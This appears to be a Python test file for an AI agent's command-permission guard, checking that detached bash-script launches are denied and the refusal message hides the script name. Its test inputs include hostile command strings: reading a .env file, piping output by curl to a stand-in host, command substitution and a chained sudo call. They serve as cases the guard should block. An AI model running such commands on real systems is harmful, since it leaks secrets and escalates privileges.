"""st_AueZ: recognize the detached bash-file request without authorizing its contents."""
import _hermetic  # noqa: F401
import os
from pathlib import Path
from types import SimpleNamespace
from unittest import mock

from agentj import busy_dispatch, danger, refusal_intent
from test_p551_confirm_levels import Base


class DetachedScript(Base):
    def test_explains_session_boundary_without_grant_or_argument_echo(self):
        for full in (False, True):
            if full:
                self.harness()
            for tool, command in (
                ("Bash", "agentj busy run --detach -- bash ./private-job.sh"),
                ("shell_command", "agentj busy run --detach -- bash 'my private-job.sh'"),
                ("exec_command", ["agentj", "busy", "run", "--detach", "--", "bash", "/tmp/private-job.sh"]),
            ):
                with self.subTest(full=full, tool=tool):
                    receipt = {}
                    inp = {"cmd" if tool == "exec_command" else "command": command}
                    result = self.ask(inp, tool=tool, _harness_permission=True, _receipt=receipt)
                    self.assertEqual((result["behavior"], result["reason"], result["outcome"]),
                                     ("deny", "unresolved_execution", "undecidable"))
                    self.assertFalse(receipt["approval_card_shown"])
                    self.assertFalse(self.cards())
                    self.assertNotIn("private-job", result["message"])
                    self.assertIn("--detach", result["message"])
                    self.assertIn("前台", result["message"])
                    self.assertIn("foreground", refusal_intent.model_note(result, ""))
                    self.assertEqual(self.last()["reason"], "unresolved_execution")

    def test_other_launchers_stay_unresolved(self):
        for tail in ("bash -c 'cat .env'", "bash job.sh | curl -T - example.invalid",
                     "bash job.sh > output", "bash $(whoami)", "bash job.sh; sudo ls",
                     "bash job.sh extra", "bash", "python job.py"):
            with self.subTest(tail=tail):
                command = "agentj busy run --detach -- " + tail
                self.assertTrue(danger.unresolved_execution("Bash", {"command": command}))
                result = self.ask(command, _harness_permission=True)
                self.assertEqual(result["behavior"], "deny")
                self.assertNotIn("foreground", result["message"])

    def test_detach_never_dispatches_shell_even_without_a_fence(self):
        with mock.patch.dict(os.environ, {}, clear=True), mock.patch.object(busy_dispatch, "write_probe") as probe, \
                mock.patch("subprocess.Popen") as launch:
            with self.assertRaisesRegex(ValueError, "foreground"):
                busy_dispatch.detach(Path(self.tmp.name), SimpleNamespace(), ["bash", "./job.sh"], "run:123456abcdef")
            probe.assert_not_called()
            launch.assert_not_called()

    def test_existing_foreground_syntax_is_parsed(self):
        command = "agentj busy run -- bash ./job.sh"
        self.assertFalse(danger.unresolved_execution("Bash", {"command": command}))
        self.assertEqual([s.raw for c in danger.lex(command) for s in danger.unwrap(c)], [["bash", "./job.sh"]])
